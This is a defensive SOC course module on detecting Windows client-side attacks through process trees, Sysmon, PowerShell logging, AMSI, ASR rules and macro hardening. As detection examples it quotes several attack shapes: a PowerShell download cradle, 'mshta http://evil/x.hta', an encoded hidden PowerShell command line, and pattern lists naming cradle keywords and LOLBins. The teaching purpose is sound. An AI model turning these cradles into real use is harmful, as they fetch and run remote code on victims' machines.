# Windows Client-Side Attacks

Course: SOC-200, Module 04 · Level 200 (OSDA) · Builds on Module 02 (Windows Endpoint Introduction —
where process, service and log fundamentals live) and Module 03 (Windows Server-Side Attacks — where you
learned to read a *service* being exploited from the outside). Module 03 was the attacker reaching a
listening service; **this module is the mirror image** — the attacker has no listening service to hit, so
they get a *user* to run their code for them. That changes everything about where the evidence lives.

This is a **defensive (OSDA) module.** You are not writing phishing lures or weaponising documents. You
**generate benign, representative client-side telemetry** — a macro that launches `calc.exe`, a script
host that pops Notepad, a shortcut that starts PowerShell — on **a Windows VM you own**, or you work from
the **small synthetic Sysmon/Security/PowerShell sample logs shipped in `lab/samples/`** (generated for
this course, no VM required). Then you do the SOC analyst's actual job: **reconstruct the parent-child
process chain, decide whether it is benign or malicious, and write the detection that would have caught
it.** Everything you run is authorised and harmless; the only "payloads" are `calc.exe` and `notepad.exe`.

> Scope and honesty. Nothing here is a working attack. The chains are real *shapes* with harmless
> *contents*. One part is genuinely hard to reproduce on a clean modern box — a default-configured
> Microsoft 365 install **blocks internet macros outright** (see §7), so the "Office spawns a shell"
> chain may not fire on your VM without you deliberately lowering a setting. Where that happens, the
> synthetic sample logs stand in, and the text says so plainly.

## Learning objectives

By the end of this module you should be able to:

1. Explain why client-side attacks move the evidence from the *network/service* layer (Module 03) to the
   **endpoint process tree**, and name the five telemetry sources a SOC uses to see them: **Sysmon**
   (process/file/network/stream events), **Security 4688** (process create + command line), **PowerShell
   4103/4104** (module + script-block logging), **AMSI**, and **Defender/Operational**.
2. Read a Windows **parent-child process chain** from raw events — joining on `ProcessGuid`/`ProcessId`
   and `ParentProcessGuid` — and recognise the **anomalous parents** that define client-side execution:
   an Office app (`winword`, `excel`, `powerpnt`, `outlook`, `mspub`, `msaccess`) or a script host
   (`wscript`, `cscript`, `mshta`) spawning a shell, LOLBin or second script host.
3. Characterise each delivery vector by the artefact it cannot avoid: **macro** (Office → child),
   **script dropper** (`wscript`/`cscript` + `.js`/`.vbs`), **LNK** (`explorer.exe` → shortcut →
   interpreter), **HTA** (`mshta.exe` + URL/`javascript:`), and the **download artefacts**
   (file-create in `Downloads`/`Temp`, **Mark-of-the-Web** Zone.Identifier stream).
4. Decode the common **PowerShell obfuscation** a dropper uses — `-EncodedCommand`/`-e`,
   `[Convert]::FromBase64String`, `-w hidden -nop`, `IEX (New-Object Net.WebClient).DownloadString(...)`
   — from script-block logs, and state why **AMSI** is what lets you see the *deobfuscated* text.
5. Write SIEM-ready detection logic for each vector (as Sysmon/EVTX field conditions and KQL/EQL-style
   pseudo-rules), triage a chain from alert to verdict, and state each rule's realistic false positives.
6. Map the module to **MITRE ATT&CK T1566** (Phishing), **T1204** (User Execution) and **T1059**
   (Command and Scripting Interpreter), and write the mitigations: parent-child analytics, **ASR rules**,
   **macro hardening**, and Mark-of-the-Web / Protected View.

## Background

### Where did the evidence go?

A *server-side* attack (Module 03) hits a service the defender can see on the wire: a crafted request to
a listening port, an exploit against `w3wp.exe` or `sqlservr.exe`, a crash or a shell spawned by a
daemon. The telemetry is network-heavy and the anomalous process has an obvious server parent.

A *client-side* attack has **no listening service to attack.** The user's workstation is not exposing
anything the attacker can reach. So the attacker inverts the problem: they send the user a file or a
link, and persuade the user to open it. The *user* — through a perfectly normal double-click — becomes
the execution primitive. This is why the kill-chain here is **Delivery → User Execution → Code
Execution**, and why the single most valuable artefact a SOC has is the **process tree**: who launched
what, as whom, with what command line.

```
   SERVER-SIDE (Mod 03)                    CLIENT-SIDE (this module)
   attacker ──exploit──▶ service           attacker ──email/web──▶ user
                         │                                         │ double-click
                         ▼                                         ▼
                 svc spawns shell                      winword.exe / mshta.exe
                 (sqlservr→cmd)                         │ spawns
   evidence: network + odd service child        ▼
                                              cmd / powershell / wscript
                                          evidence: ANOMALOUS PARENT in the process tree
```

A browser, a mail client, or Microsoft Word is *supposed* to open documents. None of them is supposed to
start `cmd.exe`. The whole discipline of this module is learning which parent→child edges are normal and
which are, essentially by definition, an intrusion.

### The process tree, and how to rebuild it from events

Every process-create event carries enough to stitch the tree back together. In **Sysmon Event ID 1** the
key fields are:

| Field | Meaning | Why the analyst cares |
|-------|---------|------------------------|
| `ProcessGuid` / `ProcessId` | identity of the new process | the join key children point back to |
| `ParentProcessGuid` / `ParentProcessId` | its creator | **the anomalous-parent test lives here** |
| `Image` | full path of the new EXE | `powershell.exe`, `mshta.exe`, … |
| `OriginalFileName` | PE-header name | survives a renamed binary (`calc.exe`→`a.exe`) |
| `CommandLine` | full args | where `-enc`, URLs, `.hta`, `IEX` show up |
| `ParentImage` / `ParentCommandLine` | the parent's EXE + args | lets you label the edge `WINWORD→cmd` |
| `User`, `IntegrityLevel` | context | medium-IL user = normal; sudden SYSTEM = escalation |
| `Hashes` | MD5/SHA256/IMPHASH | pivot to threat intel |

`ProcessGuid` is the reliable join (PIDs get reused). Reconstructing a chain is just: start at the
suspicious process, follow `ParentProcessGuid` **up** until you reach a user-initiated root (`explorer.exe`,
an Office app, a browser, Outlook), and follow `ProcessGuid`→children **down** to see what it did next.

> Security **Event 4688** carries the same idea (`NewProcessName`, `ParentProcessName`,
> `CreatorProcessId`, and — only if *Include command line in process creation events* is enabled —
> `CommandLine`). Sysmon 1 is richer (hashes, GUIDs, original name), but many enterprises only have 4688,
> so you must be fluent in both. Module 02 covered enabling both; §Detection recaps the switches.

### The five vectors and their unavoidable artefacts

Everything in this module is one of five shapes. Memorise the *parent* and the *artefact*; the payload
changes, the shape does not.

```
 1) MACRO          WINWORD/EXCEL/POWERPNT.EXE ─▶ cmd|powershell|wscript|mshta
                   artefact: Office app is the PARENT of an interpreter  (T1059.005 VBA)

 2) SCRIPT DROPPER wscript.exe|cscript.exe  loader.js|loader.vbs ─▶ powershell|cmd
                   artefact: script host with a .js/.vbs arg, often from %TEMP%/Downloads

 3) LNK            explorer.exe ─▶ (shortcut) ─▶ powershell -nop -w hidden ...
                   artefact: explorer is parent of an interpreter; .lnk CommandLine is long/odd

 4) HTA            mshta.exe  http://...  OR  mshta.exe vbscript:/javascript:
                   artefact: mshta with a URL or script: scheme; mshta spawning a shell

 5) DOWNLOAD/MOTW  browser/outlook ─▶ file written to Downloads\ or \Temp\
                   artefact: Sysmon 11 file-create + Sysmon 15 Zone.Identifier stream (MOTW)
```

The common thread: a **user-facing application is the ancestor of a scripting interpreter or LOLBin.**
Hold that sentence; most of your detections are variations on it.

### What AMSI and PowerShell logging give you

A dropper does not type `IEX (New-Object Net.WebClient).DownloadString('http://x/y')` in the clear — it
arrives base64-encoded behind `-EncodedCommand`, or string-concatenated and `-join`ed to defeat naive
string matching. Two capabilities defeat the obfuscation:

- **Script Block Logging (Event 4104, `Microsoft-Windows-PowerShell/Operational`)** records the *actual
  script blocks PowerShell compiles* — after `-EncodedCommand` is decoded. So even a fully base64'd
  command shows up as readable PowerShell in 4104. Warning-level (verbose) 4104 captures *suspicious*
  blocks even without full logging enabled.
- **AMSI (Antimalware Scan Interface)** hands the *deobfuscated* buffer — the string right before it
  executes — to the registered AV (Defender). That is what lets Defender (Event 1116/1117) alert on a
  cradle that was base64'd on the wire. AMSI covers PowerShell, VBA, JScript/VBScript and .NET.

So the analyst's rule of thumb: `-enc`/`-e` on the **command line** (Sysmon 1 / 4688) tells you
*something was hidden*; **4104 / AMSI** tells you *what it actually was*. You need both — the command line
to spot the technique, the script block to read the intent.

## Technique walkthroughs

Each walkthrough shows the **benign generator** (what you run to make the shape appear in logs) and the
**telemetry to read**. Generators only ever launch `calc.exe`/`notepad.exe`. The matching malicious shape
is described so you know what a real one would look like — you never build it.

### 1. Office macro → shell (T1204.002 / T1059.005)

**What a real one does.** A Word/Excel document contains a VBA `AutoOpen`/`Workbook_Open` macro that, on
open, calls `Shell`/`WScript.Shell.Run`/`CreateObject("WScript.Shell")` to launch an interpreter that
pulls down the next stage. Why it works: VBA is a full scripting engine inside a trusted, signed app, and
users are trained to "Enable Content."

**Benign generator (your VM).** The shipped `lab/samples/BenignMacro.vba` is a `Document_Open` macro
whose entire body is `Shell "calc.exe"`. Paste it into a macro-enabled doc you create on your own VM,
open the doc, click Enable Content — Calculator launches, and the chain is logged. (If your Office blocks
macros, use the synthetic sample instead — see §7 and the honesty note.)

**Telemetry.** Sysmon Event 1 with `ParentImage` ending `WINWORD.EXE` and `Image` ending `calc.exe`
(real: `powershell.exe`/`cmd.exe`). Representative real-world line:

```jsonc
// Sysmon EID 1 (the shape a real macro produces)
{ "EventID":1, "ParentImage":"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
  "Image":"C:\\Windows\\System32\\cmd.exe",
  "CommandLine":"cmd.exe /c powershell -w hidden -nop -enc SQBFAFgA...",
  "User":"CORP\\jsmith", "IntegrityLevel":"Medium" }
```

The detection is the edge itself: **an Office app is the parent of `cmd`/`powershell`/`wscript`/
`cscript`/`mshta`/`regsvr32`/`rundll32`.** This is one of the highest-fidelity signatures in all of
endpoint detection — legitimate Office almost never does it.

### 2. Script-host dropper (T1059.007 JScript / T1059.005 VBScript)

**What a real one does.** A `.js`, `.vbs`, `.wsf` or `.hta` arrives (often inside a zip/iso to dodge
Mark-of-the-Web), the user double-clicks, and Windows runs it under `wscript.exe` or `cscript.exe`, which
then shells out to PowerShell to fetch the payload.

**Benign generator.** `lab/samples/benign-dropper.vbs` contains one line:
`CreateObject("WScript.Shell").Run "notepad.exe"`. Double-click it (or `wscript benign-dropper.vbs`) —
Notepad opens, logged with `ParentImage` = `wscript.exe`.

**Telemetry.** Sysmon 1: `Image` = `wscript.exe`/`cscript.exe`, `CommandLine` containing a `.vbs`/`.js`
path — and crucially a **child interpreter** (`powershell`). A script host whose *parent* is `explorer.exe`
and whose *child* is `powershell -enc` is the dropper shape. Watch the path: droppers run from
`%TEMP%`, `%APPDATA%`, `Downloads\` or a mounted ISO drive letter.

### 3. LNK shortcut → interpreter (T1204.002 / T1547-adjacent)

**What a real one does.** A `.lnk` masquerades as a document (icon + double extension). Its *target* is
`powershell.exe`/`cmd.exe` with a long argument string; the visible "file" is a lure. Double-clicking runs
the hidden command under `explorer.exe`.

**Benign generator.** `lab/scripts/New-BenignClientSideTelemetry.ps1` creates `Benign.lnk` whose target is
`powershell.exe -NoProfile -Command Start-Process calc.exe` and launches it. `explorer.exe` becomes the
parent of `powershell.exe`, which starts `calc.exe`.

**Telemetry.** Sysmon 1: `ParentImage` = `explorer.exe`, `Image` = `powershell.exe`, with a
`CommandLine` far longer and odder than a human would type (`-nop -w hidden -ep bypass`, encoded blobs,
URLs). Explorer legitimately launches interpreters when a *user* types in a terminal, so the fidelity
comes from the **command-line shape**, not the edge alone.

### 4. HTA via mshta (T1218.005)

**What a real one does.** `mshta.exe` is a signed Microsoft binary that executes HTML Applications — HTML
plus VBScript/JScript with full local privileges. `mshta http://evil/x.hta` runs remote code; `mshta
vbscript:...` runs inline. It is a classic LOLBin because it is trusted and network-capable.

**Benign generator.** `lab/samples/benign.hta` contains a tiny script that runs `notepad.exe`; launch with
`mshta .\benign.hta` on your VM.

**Telemetry.** Sysmon 1: `Image` = `mshta.exe` with a `CommandLine` containing `http`/`https`, a
`javascript:`/`vbscript:` scheme, or a `.hta` from a user-writable path — and/or `mshta.exe` as the
*parent* of a shell. Legitimate mshta use is rare in modern estates; most of these are worth an alert.

### 5. Download artefacts and Mark-of-the-Web (T1566.001 / T1105)

**What a real one does.** Before any of the above, the file arrives — as a mail attachment or a browser
download. Windows tags files written by internet-zone apps with a **Mark-of-the-Web**: an alternate data
stream named `Zone.Identifier` containing `ZoneId=3`. MOTW is what triggers Protected View and macro
blocking; attackers use containers (ISO/VHD) specifically because files extracted from them historically
*lost* the mark.

**Benign generator.** `New-BenignClientSideTelemetry.ps1` writes a file to `Downloads\` and manually adds a
`Zone.Identifier` stream (`Set-Content -Stream`), simulating a downloaded file without touching the
network.

**Telemetry.** Sysmon **Event 11** (FileCreate) in `Downloads\`/`\Temp\`, and Sysmon **Event 15**
(FileCreateStreamHash) for the `Zone.Identifier` stream. Correlating a MOTW'd file with a subsequent
anomalous-parent chain is the strongest *delivery → execution* story a SOC can tell: "this exact file came
from the internet, the user opened it, and it spawned PowerShell."

## Tools reference

These are the **reading/telemetry** tools — SOC tools, not attack tools.

| Tool | Role | Key flags / fields | One-line example |
|------|------|--------------------|------------------|
| **Sysmon** v15.15 | process/file/net/stream logging | EID 1 (`ParentImage`,`CommandLine`,`OriginalFileName`,`Hashes`), 3, 11, 15, 22 | `sysmon -accepteula -i .\configs\sysmon-clientside.xml` |
| **wevtutil** / **Get-WinEvent** | query EVTX | `Get-WinEvent -FilterHashtable @{LogName='...';Id=1}` | `Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational';Id=1}` |
| **auditpol** | toggle 4688 + cmdline | `/set /subcategory:"Process Creation" /success:enable` | plus reg `ProcessCreationIncludeCmdLine_Enabled=1` |
| **PowerShell logging** | 4103 module / 4104 script block | GPO/registry `ScriptBlockLogging=1` | read `Microsoft-Windows-PowerShell/Operational` Id 4104 |
| **Defender/AMSI** | deobfuscated detections | `Microsoft-Windows-Windows Defender/Operational` 1116/1117 | `Get-MpThreatDetection` |
| **Get-MpPreference** | read/verify ASR rules | `-AttackSurfaceReductionRules_Ids/_Actions` | `(Get-MpPreference).AttackSurfaceReductionRules_Actions` |
| Course scripts | status / enable / generate / hunt | see `lab/` | `.\scripts\Watch-ClientSideChains.ps1` |

## Common pitfalls

- **Matching on `Image` alone.** `powershell.exe` is everywhere and benign. The signal is almost always
  the **edge** (`ParentImage`) and/or the **command-line shape**, not the binary.
- **Trusting the filename.** Attackers rename `powershell.exe` to `svchost.exe`/`word.exe`. Match
  `OriginalFileName` (PE header) and `Hashes`/`IMPHASH`, which a rename does not change.
- **PID reuse.** Join parent↔child on `ProcessGuid`, not `ProcessId` — PIDs are recycled within minutes
  and will stitch the wrong tree.
- **Assuming the command line is there.** 4688 has no `CommandLine` unless two settings are on; if your
  org only has 4688, confirm before you rely on argument matching.
- **Reading `-enc` and stopping.** The base64 on the command line proves *hiding*, not *intent*. Decode
  it (or read the 4104 script block / AMSI) before writing the verdict — it might be a benign installer.
- **Forgetting MOTW context.** A PowerShell cradle launched by an admin script is routine; the *same*
  cradle whose grandparent opened a MOTW'd attachment is an incident. Correlate delivery with execution.
- **One missing log source = blind spot.** 4104 and AMSI are off by default on many boxes. A detection you
  cannot feed is a detection that silently never fires — verify sources are live (Exercise 1).

## Detection and mitigation

### Parent-child analytics (the backbone)

The core detections, as field conditions (translate to your SIEM's KQL/EQL/Sigma):

```
R1  Office spawns interpreter/LOLBin   (T1059.005, T1204.002) — HIGH fidelity
    ParentImage in {WINWORD,EXCEL,POWERPNT,OUTLOOK,MSPUB,MSACCESS}.EXE
    AND Image in {cmd,powershell,pwsh,wscript,cscript,mshta,regsvr32,rundll32,
                  bitsadmin,certutil,schtasks,wmic,installutil,msbuild}.exe
    FP: almost none. Vendor add-ins can trip regsvr32/rundll32 — allowlist by hash/path.

R2  Script host with child interpreter / internet path   (T1059.007, T1059.005)
    Image in {wscript,cscript}.exe AND (child Image = powershell|cmd
        OR CommandLine matches \\(Temp|AppData|Downloads)\\ or :\\ (ISO mount))
    FP: legacy admin VBScript — allowlist known scripts by path/hash.

R3  explorer.exe launches interpreter with hostile cmdline   (LNK; T1204.002)
    ParentImage = explorer.exe AND Image in {powershell,cmd}.exe
    AND CommandLine matches (-enc|-e |frombase64|-w hidden|-nop|iex|downloadstring|http)
    FP: power users/devs. Scope by non-IT OU; lower severity, pair with MOTW (R6).

R4  mshta misuse   (T1218.005)
    Image = mshta.exe AND (CommandLine matches (http|https|javascript:|vbscript:)
        OR child Image in {powershell,cmd,wscript,cscript}.exe)
    FP: rare legacy LOB apps — allowlist specific .hta paths.

R5  Encoded / download-cradle PowerShell   (T1059.001) — read 4104, not just cmdline
    (Sysmon1/4688 CommandLine OR 4104 ScriptBlockText) matches
      (-enc |-encodedcommand|frombase64string|downloadstring|downloadfile|
       iex *\(|invoke-expression|-w hidden|-nop|net.webclient|bitstransfer)
    FP: installers/management tooling use -enc — pivot to 4104/AMSI to confirm intent.

R6  Delivery→execution correlation   (T1566.001)
    Sysmon 15 Zone.Identifier (ZoneId=3) on file F  THEN within N min
    an R1–R5 chain whose ancestry includes opening F   => escalate severity.
```

Triage flow for any hit: **(a)** rebuild the tree via `ProcessGuid`/`ParentProcessGuid` up to a
user-initiated root; **(b)** decode `-enc` / pull the 4104 script block / check AMSI (1116) for the real
command; **(c)** check for MOTW (Sysmon 15) and the originating file; **(d)** pivot on `Hashes`/`IMPHASH`
and destination (Sysmon 3/22) to intel; **(e)** verdict + which ASR/hardening would have blocked it.

### Microsoft Defender ASR rules (prevention that also logs)

Attack Surface Reduction turns the highest-fidelity detections into *blocks*. Set to Block (1) or Audit
(2); Audit mode emits Event 1122/1121 in Defender/Operational and is itself excellent telemetry. Key GUIDs:

| ASR rule | GUID | Stops |
|----------|------|-------|
| Block Office apps creating child processes | `D4F940AB-401B-4EFC-AADC-AD5F3C50688A` | R1 (macro → shell) |
| Block Office apps creating executable content | `3B576869-A4EC-4529-8536-B80A7769E899` | macro drops EXE |
| Block Win32 API calls from Office macros | `92E97FA1-2EDF-4476-BDD6-9DD0B4DDDC7B` | VBA shellcode |
| Block executable content from email/webmail | `BE9BA2D9-53EA-4CDC-84E5-9B1EEEE46550` | attachment execution |
| Block JS/VBS from launching downloaded content | `D3E037E1-3EB8-44C8-A917-57927947596D` | R2 droppers |
| Block process creations from PSExec/WMI | `D1E49AAC-8F56-4280-B9BA-993A6D77406C` | lateral follow-on |

Verify with `(Get-MpPreference).AttackSurfaceReductionRules_Ids/_Actions`.

### Macro and attachment hardening

- **Block macros from the internet** (default in current Microsoft 365, March 2022+): MOTW'd Office files
  run macros disabled with a *security-risk* banner (no "Enable Content" button). Enforce via the
  *Block macros from running in Office files from the Internet* policy so users cannot re-enable.
- **Disable VBA entirely** where the business allows (`VBAWarnings`/`Disable all macros without
  notification`); **require signed macros** elsewhere.
- Keep **Protected View** and **Mark-of-the-Web** intact; MOTW is what drives both macro-blocking and
  Protected View, so don't strip it from downloads/extractors.
- Harden the LOLBins: restrict/remove `mshta.exe`, `wscript.exe`/`cscript.exe` (set default `.js`/`.vbs`
  handler to Notepad), and constrain PowerShell with **Constrained Language Mode** + **script-block
  logging** on.
- Enable the telemetry: **Sysmon** with a tuned config, **4688 + command line**, **PowerShell 4103/4104**,
  and keep **AMSI/Defender** on.

### MITRE ATT&CK mapping

- **T1566 Phishing** — .001 Spearphishing Attachment, .002 Link. (Delivery.)
- **T1204 User Execution** — .001 Malicious Link, .002 Malicious File. (The user double-click.)
- **T1059 Command and Scripting Interpreter** — .001 PowerShell, .003 cmd, .005 VBA, .007 JS/VBScript.
- **T1218.005 mshta**, **T1137 Office Application Startup**, **T1105 Ingress Tool Transfer**,
  **T1027 Obfuscated Files/Information** (the base64/`-enc`).

## Key takeaways

- Client-side attacks have no service to hit, so the evidence is the **endpoint process tree** — rebuild
  it with `ProcessGuid`/`ParentProcessGuid`.
- Almost every vector reduces to one sentence: **a user-facing app is the ancestor of a scripting
  interpreter or LOLBin.** Office→shell is near-zero-false-positive.
- The **command line** reveals the *technique* (`-enc`, URLs, `.hta`); **4104 + AMSI** reveal the *intent*
  (the deobfuscated script). You need both.
- Match on `ParentImage` + command-line *shape* + `OriginalFileName`/hash — never on `Image` or filename
  alone.
- **ASR rules** convert the best detections into blocks and, in Audit mode, into telemetry; **macro
  hardening + MOTW** cut the delivery vector off upstream.

## Further reading

- MITRE ATT&CK: [T1566](https://attack.mitre.org/techniques/T1566/),
  [T1204](https://attack.mitre.org/techniques/T1204/),
  [T1059](https://attack.mitre.org/techniques/T1059/),
  [T1218/005](https://attack.mitre.org/techniques/T1218/005/).
- Microsoft Learn: *Attack surface reduction rules reference*; *Macros from the internet are blocked by
  default*; *Mark of the Web and the MOTW*; *About Antimalware Scan Interface (AMSI)*;
  *PowerShell Script Block Logging*.
- Microsoft Sysinternals: *Sysmon* documentation and schema (Event IDs 1, 3, 11, 15, 22).
- SwiftOnSecurity / Olaf Hartong **sysmon-modular** — public, community Sysmon configuration references.
- MITRE **LOLBAS** project (living-off-the-land binaries: `mshta`, `wscript`, `regsvr32`, `rundll32`).
